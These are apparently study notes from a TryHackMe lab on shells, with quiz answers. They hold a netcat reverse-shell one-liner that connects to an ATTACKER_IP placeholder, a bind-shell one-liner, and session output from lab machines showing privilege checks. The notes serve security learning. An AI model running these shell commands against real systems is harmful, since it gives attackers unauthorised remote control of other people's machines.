# Shells Overview 




### Reverse Shell 

- listener ```nc -l``` on AttackBox, Lab Machine connects to AttackBox   
- "connect back shell" 


(target) LabMachine machine: 
```bash 
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc ATTACKER_IP ATTACKER_PORT >/tmp/f
```

AttackBox machine: 
```bash 
attacker@kali:~$ nc -lvnp 443
listening on [any] 443 ...
connect to [10.4.99.209] from (UNKNOWN) [10.10.13.37] 59964
To run a command as administrator (user "root"), use "sudo ".
See "man sudo_root" for details.

target@tryhackme:~$
```    
<br />



### Bind Shell 

#### Q: What type of shell opens a specific port on the target for incoming connections from the attacker?
A: bind shell 

#### Q: Listening below which port number requires root access or privileged permissions?
A: 1024

-----------

 
- listener ```nc -l``` on Lab Machine, AttackBox conects to LabMachine  
- can be used when the compromised target does not allow outgoing connections 
- drawback: needs to remain active and listen for connections, which can lead to detection.
- ports below 1024 will require Netcat to be executed with elevated privileges. 



(target) LabMachine machine: 
```bash 
ubuntu@tryhackme:~$ rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | bash -i 2>&1 | nc -l 0.0.0.0 8080 > /tmp/f
```

AttackBox machine: 
```bash 
root@ip-10-67-121-47:~# pwd 
root@ip-10-67-121-47:~# /root
root@ip-10-67-121-47:~# nc -nv 10.67.157.95 8080
Connection to 10.67.157.95 8080 port [tcp/*] succeeded!
ubuntu@tryhackme:~$ whoami
whoami
ubuntu
ubuntu@tryhackme:~$ id
id
uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu),4(adm),20(dialout),24(cdrom),25(floppy),27(sudo),29(audio),30(dip),44(video),46(plugdev),117(netdev),118(lxd)
ubuntu@tryhackme:~$ sudo -l
sudo -l
Matching Defaults entries for ubuntu on tryhackme:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User ubuntu may run the following commands on tryhackme:
    (ALL : ALL) ALL
    (ALL) NOPASSWD: ALL
    (ALL) NOPASSWD: ALL
ubuntu@tryhackme:~$ pwd
pwd
/home/ubuntu
```




